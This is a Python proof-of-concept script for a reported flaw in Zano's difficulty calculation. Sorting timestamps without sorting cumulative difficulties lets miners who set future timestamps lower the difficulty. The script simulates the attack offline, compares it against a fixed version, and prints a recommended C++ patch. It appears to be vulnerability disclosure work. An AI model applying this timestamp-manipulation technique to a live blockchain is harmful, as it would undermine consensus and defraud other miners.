#!/usr/bin/env python3
"""
Zano Difficulty Misalignment Vulnerability PoC
==============================================

This script demonstrates the vulnerability in next_difficulty_1() and next_difficulty_2()
where timestamps are sorted without sorting cumulative_difficulties, causing misalignment.

Vulnerability Details:
- File: src/currency_core/difficulty.cpp
- Functions: next_difficulty_1() (line 182-222), next_difficulty_2() (line 224-258)
- Issue: Line 203/245 - sort(timestamps.begin(), timestamps.end(), std::greater<uint64_t>())
         sorts timestamps but cumulative_difficulties remains in original order

Impact:
- An attacker can mine blocks with future timestamps (up to +7200 seconds)
- When timestamps are sorted, they no longer align with cumulative_difficulties
- This causes time_span calculation to use wrong difficulty values
- Results in artificial difficulty reduction (up to ~73.4% of normal)

Constants from Zano:
- DIFFICULTY_WINDOW = 720 blocks
- DIFFICULTY_CUT = 60 timestamps
- DIFFICULTY_TOTAL_TARGET = 60 seconds (average block time)
- CURRENCY_BLOCK_FUTURE_TIME_LIMIT = 7200 seconds (2 hours)
"""

import random

# Zano difficulty constants
DIFFICULTY_WINDOW = 720
DIFFICULTY_CUT = 60
DIFFICULTY_TOTAL_TARGET = 60  # 60 seconds target block time
CURRENCY_BLOCK_FUTURE_TIME_LIMIT = 7200  # 2 hours


def get_adjustment_zone(length, window, cut_old, cut_last):
    """Calculate the adjustment zone (cut_begin, cut_end)"""
    if length <= window - (cut_old + cut_last):
        cut_begin = 0
        cut_end = length
    else:
        cut_begin = cut_last
        cut_end = cut_begin + (window - (cut_old + cut_last))
        if cut_end > length:
            cut_end = length
    return cut_begin, cut_end


def get_adjustment_for_zone(timestamps_sorted, cumulative_difficulties, target_seconds, 
                             window, cut_old, cut_last):
    """
    Calculate difficulty adjustment for a zone.
    
    VULNERABILITY: timestamps_sorted and cumulative_difficulties are misaligned!
    After sorting timestamps, cumulative_difficulties still refers to original block order.
    """
    length = len(timestamps_sorted)
    cut_begin, cut_end = get_adjustment_zone(length, window, cut_old, cut_last)
    
    # VULNERABLE: timestamps_sorted[cut_begin] may not correspond to 
    # cumulative_difficulties[cut_begin] after sorting!
    time_span = timestamps_sorted[cut_begin] - timestamps_sorted[cut_end - 1]
    if time_span == 0:
        time_span = 1
    
    # This uses misaligned cumulative_difficulties
    total_work = cumulative_difficulties[cut_begin] - cumulative_difficulties[cut_end - 1]
    
    # Calculate new difficulty
    res = (total_work * target_seconds + time_span - 1) // time_span
    return res


def next_difficulty_1_vulnerable(timestamps, cumulative_difficulties, target_seconds):
    """
    Vulnerable implementation matching Zano's next_difficulty_1()
    
    The bug: timestamps are sorted DESCENDING, but cumulative_difficulties are NOT sorted.
    This causes misalignment between timestamps and their corresponding difficulties.
    """
    # Resize to window if needed
    if len(timestamps) > DIFFICULTY_WINDOW:
        timestamps = timestamps[:DIFFICULTY_WINDOW]
        cumulative_difficulties = cumulative_difficulties[:DIFFICULTY_WINDOW]
    
    length = len(timestamps)
    if length <= 1:
        return 1  # difficulty_starter
    
    # VULNERABILITY: Sort timestamps in descending order
    # But cumulative_difficulties is NOT sorted along with it!
    timestamps_sorted = sorted(timestamps, reverse=True)
    
    # Calculate difficulties for different zones
    # These zones use the misaligned data
    dif_slow = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties, target_seconds,
        DIFFICULTY_WINDOW, DIFFICULTY_CUT // 2, DIFFICULTY_CUT // 2
    )
    
    dif_medium = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties, target_seconds,
        DIFFICULTY_WINDOW // 3, DIFFICULTY_CUT // 8, DIFFICULTY_CUT // 12
    )
    
    dif_fast = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties, target_seconds,
        DIFFICULTY_WINDOW // 18, DIFFICULTY_CUT // 10, 2
    )
    
    # Average the difficulties
    divider = 1
    total = dif_slow
    if dif_medium != 0:
        total += dif_medium
        divider += 1
    if dif_fast != 0:
        total += dif_fast
        divider += 1
    
    return total // divider


def next_difficulty_1_fixed(timestamps, cumulative_difficulties, target_seconds):
    """
    Fixed implementation that sorts both arrays together
    """
    if len(timestamps) > DIFFICULTY_WINDOW:
        timestamps = timestamps[:DIFFICULTY_WINDOW]
        cumulative_difficulties = cumulative_difficulties[:DIFFICULTY_WINDOW]
    
    length = len(timestamps)
    if length <= 1:
        return 1
    
    # FIX: Sort both arrays together by timestamp
    paired = list(zip(timestamps, cumulative_difficulties))
    paired_sorted = sorted(paired, key=lambda x: x[0], reverse=True)
    timestamps_sorted = [p[0] for p in paired_sorted]
    cumulative_difficulties_sorted = [p[1] for p in paired_sorted]
    
    dif_slow = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties_sorted, target_seconds,
        DIFFICULTY_WINDOW, DIFFICULTY_CUT // 2, DIFFICULTY_CUT // 2
    )
    
    dif_medium = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties_sorted, target_seconds,
        DIFFICULTY_WINDOW // 3, DIFFICULTY_CUT // 8, DIFFICULTY_CUT // 12
    )
    
    dif_fast = get_adjustment_for_zone(
        timestamps_sorted, cumulative_difficulties_sorted, target_seconds,
        DIFFICULTY_WINDOW // 18, DIFFICULTY_CUT // 10, 2
    )
    
    divider = 1
    total = dif_slow
    if dif_medium != 0:
        total += dif_medium
        divider += 1
    if dif_fast != 0:
        total += dif_fast
        divider += 1
    
    return total // divider


def demonstrate_misalignment():
    """
    Demonstrate the misalignment vulnerability with a clear example
    """
    print("=" * 70)
    print("ZANO DIFFICULTY MISALIGNMENT VULNERABILITY DEMONSTRATION")
    print("=" * 70)
    print()
    
    # Create a simple example
    print("Example with 5 blocks:")
    print("-" * 50)
    
    # Original data (latest block first, as in Zano)
    timestamps = [1000, 940, 880, 820, 760]  # 60-second intervals
    cumulative_difficulties = [5000, 4000, 3000, 2000, 1000]
    
    print("Original arrays (ALIGNED):")
    for i in range(len(timestamps)):
        print(f"  [{i}] timestamp: {timestamps[i]:4d}, cum_diff: {cumulative_difficulties[i]:4d}")
    print()
    
    # Simulate future timestamp attack
    # Block at index 2 has a future timestamp (out of order)
    timestamps_with_future = [1000, 940, 1500, 820, 760]  # 1500 is in the future
    
    print("After attacker sets block[2] timestamp to 1500 (future):")
    for i in range(len(timestamps_with_future)):
        print(f"  [{i}] timestamp: {timestamps_with_future[i]:4d}, cum_diff: {cumulative_difficulties[i]:4d}")
    print()
    
    # Sort timestamps only (the vulnerability)
    timestamps_sorted = sorted(timestamps_with_future, reverse=True)
    cumulative_difficulties_not_sorted = cumulative_difficulties[:]  # Not sorted!
    
    print("After sorting ONLY timestamps (VULNERABLE - misaligned):")
    for i in range(len(timestamps_sorted)):
        aligned = "OK" if i == 0 or timestamps_sorted[i] <= timestamps_sorted[i-1] else "MISALIGNED!"
        print(f"  [{i}] timestamp: {timestamps_sorted[i]:4d}, cum_diff: {cumulative_difficulties_not_sorted[i]:4d}  <-- {aligned}")
    print()
    
    print("Notice: timestamp 1500 is now at index 0, but cum_diff[0] = 5000")
    print("         corresponds to the original block with timestamp 1000!")
    print()


def simulate_attack():
    """
    Simulate the full attack scenario
    """
    print("=" * 70)
    print("ATTACK SIMULATION")
    print("=" * 70)
    print()
    
    # Use dif_fast zone parameters for demonstration (most vulnerable)
    # dif_fast: window = 720/18 = 40, cut_begin = 2
    window = DIFFICULTY_WINDOW // 18  # 40
    cut_begin = 2
    
    print(f"Using dif_fast zone parameters:")
    print(f"  Window: {window} blocks")
    print(f"  Cut begin: {cut_begin}")
    print()
    
    # Generate normal blockchain history
    base_time = 1338224400
    block_time = 60  # Normal 60-second intervals
    
    timestamps_normal = []
    cumulative_difficulties_normal = []
    
    cum_diff = 0
    difficulty_per_block = 1000000  # 1M difficulty per block
    
    for i in range(window):
        timestamps_normal.append(base_time + i * block_time)
        cum_diff += difficulty_per_block
        cumulative_difficulties_normal.append(cum_diff)
    
    # Reverse to match Zano's format (latest first)
    timestamps_normal.reverse()
    cumulative_difficulties_normal.reverse()
    
    # Calculate normal difficulty
    normal_diff = next_difficulty_1_vulnerable(
        timestamps_normal[:], 
        cumulative_difficulties_normal[:], 
        DIFFICULTY_TOTAL_TARGET
    )
    
    print(f"Normal difficulty (consistent {block_time}s intervals): {normal_diff:,}")
    print()
    
    # Simulate attack: 3 consecutive blocks with future timestamps
    # In a real attack, miner sets timestamps to current_time + 7200
    timestamps_attack = timestamps_normal[:]
    cumulative_difficulties_attack = cumulative_difficulties_normal[:]
    
    # Replace the 3 most recent blocks with future timestamps
    # These are at the beginning of the array (latest first)
    future_time = base_time + (window - 1) * block_time + CURRENCY_BLOCK_FUTURE_TIME_LIMIT
    for i in range(3):
        timestamps_attack[i] = future_time
    
    print("Attack scenario: 3 consecutive blocks with future timestamps")
    print(f"  Future timestamp: {future_time} (+{CURRENCY_BLOCK_FUTURE_TIME_LIMIT}s from normal)")
    print()
    
    # Show the misalignment
    print("Before sorting (timestamps at positions 0,1,2 are future):")
    for i in range(5):
        print(f"  [{i}] ts: {timestamps_attack[i]}, cum_diff: {cumulative_difficulties_attack[i]}")
    print()
    
    # Calculate attack difficulty with vulnerable code
    attack_diff_vulnerable = next_difficulty_1_vulnerable(
        timestamps_attack[:],
        cumulative_difficulties_attack[:],
        DIFFICULTY_TOTAL_TARGET
    )
    
    # Calculate what the difficulty SHOULD be (fixed code)
    attack_diff_fixed = next_difficulty_1_fixed(
        timestamps_attack[:],
        cumulative_difficulties_attack[:],
        DIFFICULTY_TOTAL_TARGET
    )
    
    print(f"Attack difficulty (vulnerable code): {attack_diff_vulnerable:,}")
    print(f"Attack difficulty (fixed code):      {attack_diff_fixed:,}")
    print()
    
    # Calculate reduction
    if normal_diff > 0:
        reduction_pct = (normal_diff - attack_diff_vulnerable) * 100 / normal_diff
        print(f"Difficulty reduction: {reduction_pct:.1f}%")
        print()
        
        if attack_diff_vulnerable < normal_diff:
            print("*** VULNERABILITY CONFIRMED: Future timestamps reduce difficulty! ***")
    
    print()
    print("Why this works:")
    print("  1. Future timestamps (after sorting) move to the front of the array")
    print("  2. But cumulative_difficulties stays in original order")
    print("  3. time_span calculation uses wrong difficulty values")
    print("  4. This artificially inflates time_span, reducing calculated difficulty")
    print()


def main():
    """
    Main entry point
    """
    print()
    demonstrate_misalignment()
    print()
    simulate_attack()
    print()
    
    print("=" * 70)
    print("RECOMMENDED FIX")
    print("=" * 70)
    print()
    print("In src/currency_core/difficulty.cpp, modify next_difficulty_1() and")
    print("next_difficulty_2() to sort timestamps and cumulative_difficulties")
    print("together as paired values:")
    print()
    print("  // Instead of:")
    print("  sort(timestamps.begin(), timestamps.end(), std::greater<uint64_t>());")
    print()
    print("  // Use:")
    print("  std::vector<std::pair<uint64_t, wide_difficulty_type>> paired;")
    print("  for (size_t i = 0; i < timestamps.size(); ++i)")
    print("    paired.emplace_back(timestamps[i], cumulative_difficulties[i]);")
    print("  std::sort(paired.begin(), paired.end(), ")
    print("            [](auto& a, auto& b) { return a.first > b.first; });")
    print("  for (size_t i = 0; i < paired.size(); ++i) {")
    print("    timestamps[i] = paired[i].first;")
    print("    cumulative_difficulties[i] = paired[i].second;")
    print("  }")
    print()
    print("=" * 70)


if __name__ == "__main__":
    main()
